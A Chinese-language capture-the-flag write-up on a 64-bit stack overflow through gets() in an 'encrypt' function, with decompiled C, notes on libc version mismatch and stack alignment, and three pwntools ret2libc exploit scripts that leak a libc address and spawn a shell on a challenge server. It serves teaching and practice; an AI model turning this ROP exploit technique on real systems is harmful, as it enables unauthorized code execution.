


# 写在前面：
- 自己的exp远程跑不起来是因为用的是本地的libc，远程的libc和本地不同，所以会引发远程代码崩溃。用LibcSearch改写后的就能成功运行。

<font size=8 color=yellow>一定要注意的两个事情（遭了很多次）</font>

 - **第一**就是一**定要注意远程打靶时目标机的libc版本很可能会和自己本地的不同**，如果本地exp成功了，远程不行，有可能就是因为libc版本不同的问题（可以用libcsearch解决）
 LibcSearch的使用步骤：
  1. from LibcSearch import LibcSearch
  2. libc = LibcSearch('puts/gets'，泄露的地址（与前一个参数相同的sym）【leak_addr】)
  3. libc_base = leak_addr - libc.dump('puts/gets')
  4. system = libc_base + libc.dump('system')
  5. binsh = libc_base + libc.dump('str_bin_sh')

- **第二**就是一定要注意在amd64下，**system前面可能需要栈对齐**，最好加两个ret滑栈

# 分析：

- x64，partial RELO，栈溢出

![Pasted image 20260320175953.png](<../pictures/Pasted image 20260320175953.png>)

```c
int encrypt()
{
  size_t v0; // rbx4
  char s[48]; // [rsp+0h] [rbp-50h] BYREF
  __int16 v3; // [rsp+30h] [rbp-20h]

  memset(s, 0, sizeof(s));
  v3 = 0;
  puts("Input your Plaintext to be encrypted");
  gets(s);
  while ( 1 )
  {
    v0 = (unsigned int)x;
    if ( v0 >= strlen(s) )
      break;
    if ( s[x] <= 96 || s[x] > 122 )
    {
      if ( s[x] <= 64 || s[x] > 90 )
      {
        if ( s[x] > 47 && s[x] <= 57 )
          s[x] ^= 0xFu;
      }
      else
      {
        s[x] ^= 0xEu;
      }
    }
    else
    {
      s[x] ^= 0xDu;
    }
    ++x;
  }
  puts("Ciphertext");
  return puts(s);
}
```


# 栈溢出点：encrypt - gets

- 由于动态链接且没有system以及binsh，所以考虑泄露地址后用libc getshell
- 可以看到有对输入字符串的变化操作，但是这个只对s中的有影响，栈溢出溢出部分没影响，直接跳过
- 然后就是先泄露再溢出执行getshell了


# 自己写的exp（只有第一个能本地运行，但远程打靶会超时）
```python
from pwn import *

context(arch='amd64', os='linux')
context.log_level = 'debug'

# p = process('./a')
p = remote('node5.buuoj.cn', 28902)
# gdb.attach(p, 'b *0x400AD6')

elf = ELF('./a')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

puts = elf.plt['puts']
gets_got = elf.got['gets']
main_addr = 0x400B28
pop_rdi = 0x0000000000400c83

payload = b'a' * 0x50 + p64(0xdeadbeaf) + p64(pop_rdi) + p64(gets_got) + p64(puts)
payload += p64(main_addr)

p.recvuntil(b'Input your choice!')
p.send(b'1\n')
p.recvuntil(b'Input your Plaintext to be encrypted\n')
p.sendline(payload)
print(p.recvuntil(b'\n'))
print(p.recvuntil(b'\n'))

leak_addr = u64(p.recv(6).ljust(8, b'\x00'))
print(leak_addr)

base_addr = leak_addr - libc.symbols['gets']
libc.address = base_addr

system = libc.sym['system']
binsh = next(libc.search(b'/bin/sh'))

ret = 0x00000000004006b9
hack = b'a' * 0x50 + p64(0xdeadbeaf) + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)

p.recvuntil(b'Input your choice!')
p.send(b'1\n')
p.recvuntil(b'Input your Plaintext to be encrypted\n')
p.sendline(hack)

p.interactive()
```

```python
from pwn import *

context(arch='amd64', os='linux')

p = process('./a')

elf = ELF('./a')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

puts = elf.plt['puts']
gets_got = elf.got['gets']
gets_plt = elf.plt['gets']
pop_rdi = 0x0000000000400c83
ret = 0x00000000004006b9
main_addr = 0x400B28
data_a = 0x602100

payload = b'a' * 0x50 + p64(0xdeadbeaf) + p64(pop_rdi) + p64(gets_got) + p64(puts)
payload += p64(main_addr)

p.recvuntil(b'Input your choice!')
p.send(b'1\n')
p.recvuntil(b'Input your Plaintext to be encrypted\n')
p.sendline(payload)
print('1 ok')
p.recvuntil(b'\n')
print(p.recvline())

leak_addr = u64(p.recv(6).ljust(8, b'\x00'))
print(hex(leak_addr))

base_addr = leak_addr - libc.symbols['gets']
libc.address = base_addr
one_gadget = 0xfb06f + libc.address
system = libc.sym['system']
binsh = next(libc.search(b'/bin/sh'))

payload2 = b'a'*0x50 + p64(0xdeadbeaf) + p64(one_gadget)
p.recvuntil(b'Input your choice!')
p.send(b'1\n')
p.recvuntil(b'Input your Plaintext to be encrypted\n')
print(3)
p.sendline(payload2)

p.interactive()
```


# 能打靶的exp：

```python
from pwn import *
from LibcSearcher import LibcSearcher
context(arch='amd64', os='linux', log_level='debug')
# r = process('./a')
e = ELF('./a')
r = remote('node5.buuoj.cn', 25472)


# def enc(message):
#     ans = ''
#     for k in message:
#         k = ord(k)
#         if (k <= 96 or k > 122):
#             if (k <= 64 or k > 90):
#                 if (k > 47 and k <= 57):
#                     k ^= 0xf
#             else:
#                 k ^= 0xe
#         else:
#             k ^= 0xd
#         ans += chr(k)


puts_got = 0x602020
puts_plt = 0x6020C0
rdi_ret = 0x400C83
ret = 0x4006b9
start_addr = 0x400790

payload = b'a'*(0x50+8)+p64(rdi_ret)+p64(e.got['puts']) + \
    p64(e.plt['puts'])+p64(start_addr)
r.recvuntil(b'Input your choice!')
r.sendline(b'1')
r.recvuntil(b'be encrypted')
r.sendline(payload)

libc_puts = u64(r.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
print(hex(libc_puts))
libc = LibcSearcher('puts', libc_puts)
libc_base = libc_puts-libc.dump('puts')
system_addr = libc_base+libc.dump('system')
binsh_addr = libc_base+libc.dump('str_bin_sh')
print(hex(binsh_addr))

payload = b'a'*(0x50+8)+p64(ret)+p64(rdi_ret)+p64(binsh_addr) + \
    p64(system_addr)
r.recvuntil(b'Input your choice!')
r.sendline(b'1')
r.recvuntil(b'be encrypted')
r.sendline(payload)
r.interactive()
```